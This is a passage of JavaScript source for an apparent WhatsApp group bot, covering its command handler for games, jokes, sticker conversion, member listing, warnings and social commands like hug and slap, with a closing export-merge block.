            case "hidetag": { if(!isGroup)return await daddyshy.sendMessage(from,{text:"❌ Group only."},{quoted:msg});if(!isAdmin)return await daddyshy.sendMessage(from,{text:"❌ Admin only."},{quoted:msg});return await daddyshy.sendMessage(from,{text:args.join(" ")||"📢",mentions:groupMembers.map(p=>p.id)},{quoted:msg}) }
            case "afk": { if(!global.__afk)global.__afk={};global.__afk[sender]=args.join(" ")||"AFK";return await daddyshy.sendMessage(from,{text:`😴 AFK: ${args.join(" ")||"AFK"}`},{quoted:msg}) }
            case "8ball": { const a=["Yes ✅","No ❌","Maybe 🤔","Definitely 💯","Ask later ⏳","Very likely 🎯","Don't count on it 🙅"];return await daddyshy.sendMessage(from,{text:`🎱 ${a[Math.floor(Math.random()*a.length)]}`},{quoted:msg}) }
            case "dice": { return await daddyshy.sendMessage(from,{text:`🎲 ${Math.floor(Math.random()*6)+1}`},{quoted:msg}) }
            case "flip": case "coin": { return await daddyshy.sendMessage(from,{text:`🪙 ${Math.random()<0.5?"Heads":"Tails"}`},{quoted:msg}) }
            case "joke": { const j=["Too many bugs.","You might not get this UDP joke.","He used up all his cache.","127 bugs in the code."];return await daddyshy.sendMessage(from,{text:`😂 ${j[Math.floor(Math.random()*j.length)]}`},{quoted:msg}) }
            case "fact": { const f=["Honey never spoils.","Octopuses have 3 hearts.","A Venus day > Venus year.","Bananas are berries."];return await daddyshy.sendMessage(from,{text:`🧠 ${f[Math.floor(Math.random()*f.length)]}`},{quoted:msg}) }
            case "quote": { const q=["Predict the future by inventing it.","Simplicity is efficiency.","Code like humor — if explained, it's bad.","Solve the problem, then code."];return await daddyshy.sendMessage(from,{text:`💬 "${q[Math.floor(Math.random()*q.length)]}"`},{quoted:msg}) }
            case "calc": { const e=args.join(" ");if(!e)return await daddyshy.sendMessage(from,{text:"❌ .calc 2+2"},{quoted:msg});if(!/^[0-9+\-*/%().\s]+$/.test(e))return await daddyshy.sendMessage(from,{text:"❌ Numbers only."},{quoted:msg});try{return await daddyshy.sendMessage(from,{text:`🧮 ${e} = ${Function('"use strict";return('+e+')')()}`},{quoted:msg})}catch{return await daddyshy.sendMessage(from,{text:"❌ Invalid."},{quoted:msg})} }
            case "time": { return await daddyshy.sendMessage(from,{text:`🕒 ${new Date().toUTCString()}`},{quoted:msg}) }
            case "getpp": { if(!isGroup)return await daddyshy.sendMessage(from,{text:"❌ Group only."},{quoted:msg});try{const u=await daddyshy.profilePictureUrl(from,"image");await daddyshy.sendMessage(from,{image:{url:u},caption:"📸"},{quoted:msg})}catch{await daddyshy.sendMessage(from,{text:"❌ No photo."},{quoted:msg})}break }
            case "sticker": { const q=msg.message?.extendedTextMessage?.contextInfo?.quotedMessage;if(!q?.imageMessage)return await daddyshy.sendMessage(from,{text:"❌ Reply to image with .sticker"},{quoted:msg});try{const s=await downloadMediaMessage({key:msg.key,message:q},"buffer",{},{logger:pinoLib({level:"silent"}),reuploadRequest:daddyshy.updateMediaMessage});await daddyshy.sendMessage(from,{sticker:s},{quoted:msg})}catch(e){await daddyshy.sendMessage(from,{text:`❌ ${e.message}`},{quoted:msg})}break }
            case "toimg": { const q=msg.message?.extendedTextMessage?.contextInfo?.quotedMessage;if(!q?.stickerMessage)return await daddyshy.sendMessage(from,{text:"❌ Reply to sticker with .toimg"},{quoted:msg});try{const s=await downloadMediaMessage({key:msg.key,message:q},"buffer",{},{logger:pinoLib({level:"silent"}),reuploadRequest:daddyshy.updateMediaMessage});await daddyshy.sendMessage(from,{image:s,caption:"🖼️"},{quoted:msg})}catch(e){await daddyshy.sendMessage(from,{text:`❌ ${e.message}`},{quoted:msg})}break }
            case "qr": { const t=args.join(" ");if(!t)return await daddyshy.sendMessage(from,{text:"❌ .qr <text>"},{quoted:msg});return await daddyshy.sendMessage(from,{image:{url:`https://api.qrserver.com/v1/create-qr-code/?size=400x400&data=${encodeURIComponent(t)}`},caption:`QR: ${t}`},{quoted:msg}) }



            case "id": case "myid": case "whoami": {
                return await daddyshy.sendMessage(from, { text: `🆔 Your ID: ${cleanSender}\n📍 Chat: ${from}` }, { quoted: msg })
            }
            case "admins": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                const a = groupMembers.filter(p => p.admin !== null)
                return await daddyshy.sendMessage(from, { text: `👑 ${a.length} admins:\n${a.map(p => `@${String(p.id).split("@")[0]}`).join("\n")}`, mentions: a.map(p => p.id) }, { quoted: msg })
            }
            case "members": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                const m = groupMembers.slice(0, 50)
                return await daddyshy.sendMessage(from, { text: `👥 ${groupMembers.length} members:\n${m.map(p => `@${String(p.id).split("@")[0]}`).join("\n")}`, mentions: m.map(p => p.id) }, { quoted: msg })
            }
            case "membercount": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                return await daddyshy.sendMessage(from, { text: `👥 Members: ${groupMembers.length}` }, { quoted: msg })
            }
            case "say": case "echo": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "❌ Owner only." }, { quoted: msg })
                const t = args.join(" ")
                if (!t) return await daddyshy.sendMessage(from, { text: "❌ Usage: .say <text>" }, { quoted: msg })
                return await daddyshy.sendMessage(from, { text: t }, { quoted: msg })
            }
            case "warnlist": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                const gs = getGroupSetting(from)
                const w = Object.entries(gs.warns || {})
                if (!w.length) return await daddyshy.sendMessage(from, { text: "✅ No warnings." }, { quoted: msg })
                return await daddyshy.sendMessage(from, { text: `⚠️ Warned:\n${w.map(([u, c]) => `@${u.split("@")[0]} — ${c}/3`).join("\n")}`, mentions: w.map(([u]) => u) }, { quoted: msg })
            }
            case "clearwarn": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                if (!isAdmin) return await daddyshy.sendMessage(from, { text: "❌ Admin only." }, { quoted: msg })
                const t = msg.message?.extendedTextMessage?.contextInfo?.participant || msg.mentionedJid?.[0]
                if (!t) return await daddyshy.sendMessage(from, { text: "❌ Mention or reply." }, { quoted: msg })
                const gs = getGroupSetting(from)
                delete gs.warns[t]
                saveGroupSettings()
                return await daddyshy.sendMessage(from, { text: `✅ Cleared warnings for @${t.split("@")[0]}`, mentions: [t] }, { quoted: msg })
            }
            case "resetwarn": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                if (!isAdmin) return await daddyshy.sendMessage(from, { text: "❌ Admin only." }, { quoted: msg })
                const gs = getGroupSetting(from)
                gs.warns = {}
                saveGroupSettings()
                return await daddyshy.sendMessage(from, { text: "✅ All warnings reset." }, { quoted: msg })
            }
            case "date": {
                return await daddyshy.sendMessage(from, { text: `📅 ${new Date().toLocaleDateString()}` }, { quoted: msg })
            }
            case "clock": {
                return await daddyshy.sendMessage(from, { text: `🕐 ${new Date().toLocaleTimeString()}` }, { quoted: msg })
            }
            case "countdown": {
                const n = parseInt(args[0])
                if (!n || n < 1 || n > 60) return await daddyshy.sendMessage(from, { text: "❌ Usage: .countdown <1-60>" }, { quoted: msg })
                for (let i = n; i > 0; i--) { await daddyshy.sendMessage(from, { text: `⏱️ ${i}` }); await sleep(1, "s") }
                return await daddyshy.sendMessage(from, { text: "✅ Done!" }, { quoted: msg })
            }
            case "random": {
                const a = parseInt(args[0]) || 1
                const b = parseInt(args[1]) || 100
                return await daddyshy.sendMessage(from, { text: `🎲 ${Math.floor(Math.random() * (b - a + 1)) + a}` }, { quoted: msg })
            }
            case "upper": {
                return await daddyshy.sendMessage(from, { text: args.join(" ").toUpperCase() || "❌" }, { quoted: msg })
            }
            case "lower": {
                return await daddyshy.sendMessage(from, { text: args.join(" ").toLowerCase() || "❌" }, { quoted: msg })
            }
            case "reverse": {
                const t = args.join(" ")
                if (!t) return await daddyshy.sendMessage(from, { text: "❌ Usage: .reverse <text>" }, { quoted: msg })
                return await daddyshy.sendMessage(from, { text: t.split("").reverse().join("") }, { quoted: msg })
            }
            case "len": {
                return await daddyshy.sendMessage(from, { text: `📏 ${args.join(" ").length} chars` }, { quoted: msg })
            }
            case "truth": {
                const t = ["What's your biggest fear?", "Most embarrassing moment?", "Ever lied to your best friend?", "Secret talent?", "Last lie you told?"]
                return await daddyshy.sendMessage(from, { text: `❓ ${t[Math.floor(Math.random() * t.length)]}` }, { quoted: msg })
            }
            case "dare": {
                const d = ["Send a selfie now", "Text your crush 'hi'", "Sing in a voice note", "Do 10 pushups", "Say the alphabet backward"]
                return await daddyshy.sendMessage(from, { text: `🎯 ${d[Math.floor(Math.random() * d.length)]}` }, { quoted: msg })
            }
            case "roast": {
                const r = ["You're like a cloud — when you disappear, it's a beautiful day.", "You bring everyone joy... when you leave the room.", "I'd agree with you but then we'd both be wrong.", "Somewhere a tree is working hard to produce oxygen for you. You owe it an apology.", "You're not stupid; you just have bad luck when thinking."]
                return await daddyshy.sendMessage(from, { text: `🔥 ${r[Math.floor(Math.random() * r.length)]}` }, { quoted: msg })
            }
            case "compliment": {
                const c = ["You're amazing!", "You make the world better.", "Your smile is contagious.", "You're smarter than you think.", "You're doing great!"]
                return await daddyshy.sendMessage(from, { text: `💐 ${c[Math.floor(Math.random() * c.length)]}` }, { quoted: msg })
            }
            case "pickup": {
                const p = ["Are you a magician? When I look at you, everyone else disappears.", "Do you have a map? I keep getting lost in your eyes.", "Are you Wi-Fi? I'm feeling a connection.", "Is your name Google? You have everything I've been searching for.", "Are you a parking ticket? You've got FINE written all over you."]
                return await daddyshy.sendMessage(from, { text: `😘 ${p[Math.floor(Math.random() * p.length)]}` }, { quoted: msg })
            }
            case "rate": {
                const t = args.join(" ")
                if (!t) return await daddyshy.sendMessage(from, { text: "❌ Usage: .rate <thing>" }, { quoted: msg })
                return await daddyshy.sendMessage(from, { text: `⭐ ${t}: ${Math.floor(Math.random() * 11)}/10` }, { quoted: msg })
            }
            case "rps": {
                const pick = (args[0] || "").toLowerCase()
                if (!["rock", "paper", "scissors"].includes(pick)) return await daddyshy.sendMessage(from, { text: "❌ rock/paper/scissors" }, { quoted: msg })
                const opts = ["rock", "paper", "scissors"]
                const bot = opts[Math.floor(Math.random() * 3)]
                const win = (pick === "rock" && bot === "scissors") || (pick === "paper" && bot === "rock") || (pick === "scissors" && bot === "paper")
                return await daddyshy.sendMessage(from, { text: `You: ${pick}\nBot: ${bot}\n${pick === bot ? "🤝 Draw" : win ? "🎉 You win" : "🤖 Bot wins"}` }, { quoted: msg })
            }
            case "slap": {
                const t = msg.message?.extendedTextMessage?.contextInfo?.participant || msg.mentionedJid?.[0]
                const who = t ? `@${t.split("@")[0]}` : "the air"
                return await daddyshy.sendMessage(from, { text: `👋 @${cleanSender.split("@")[0]} slapped ${who}`, mentions: t ? [t, sender] : [sender] }, { quoted: msg })
            }
            case "hug": {
                const t = msg.message?.extendedTextMessage?.contextInfo?.participant || msg.mentionedJid?.[0]
                const who = t ? `@${t.split("@")[0]}` : "everyone"
                return await daddyshy.sendMessage(from, { text: `🤗 @${cleanSender.split("@")[0]} hugs ${who}`, mentions: t ? [t, sender] : [sender] }, { quoted: msg })
            }
            case "pat": {
                const t = msg.message?.extendedTextMessage?.contextInfo?.participant || msg.mentionedJid?.[0]
                const who = t ? `@${t.split("@")[0]}` : "the air"
                return await daddyshy.sendMessage(from, { text: `🖐️ @${cleanSender.split("@")[0]} pats ${who}`, mentions: t ? [t, sender] : [sender] }, { quoted: msg })
            }
            case "highfive": {
                const t = msg.message?.extendedTextMessage?.contextInfo?.participant || msg.mentionedJid?.[0]
                const who = t ? `@${t.split("@")[0]}` : "the air"
                return await daddyshy.sendMessage(from, { text: `🙏 @${cleanSender.split("@")[0]} high-fives ${who}`, mentions: t ? [t, sender] : [sender] }, { quoted: msg })
            }
            case "iq": {
                return await daddyshy.sendMessage(from, { text: `🧠 IQ: ${Math.floor(Math.random() * 100) + 50}` }, { quoted: msg })
            }

            default:
                break;
        }
    } catch (err) {
        console.log(chalk.red("ᴅᴇᴍᴏɴ ᴄᴏʀᴇ ᴇʀʀᴏʀ:"), err)
    }
})
}

// END-OF-FILE EXPORT MERGE (injected)
try { const _h = _PX_HELPERS; if (typeof module.exports === 'function') { for (const k of Object.keys(_h)) module.exports[k] = _h[k]; } } catch (e) { console.error('[EXPORT MERGE]', e.message); }
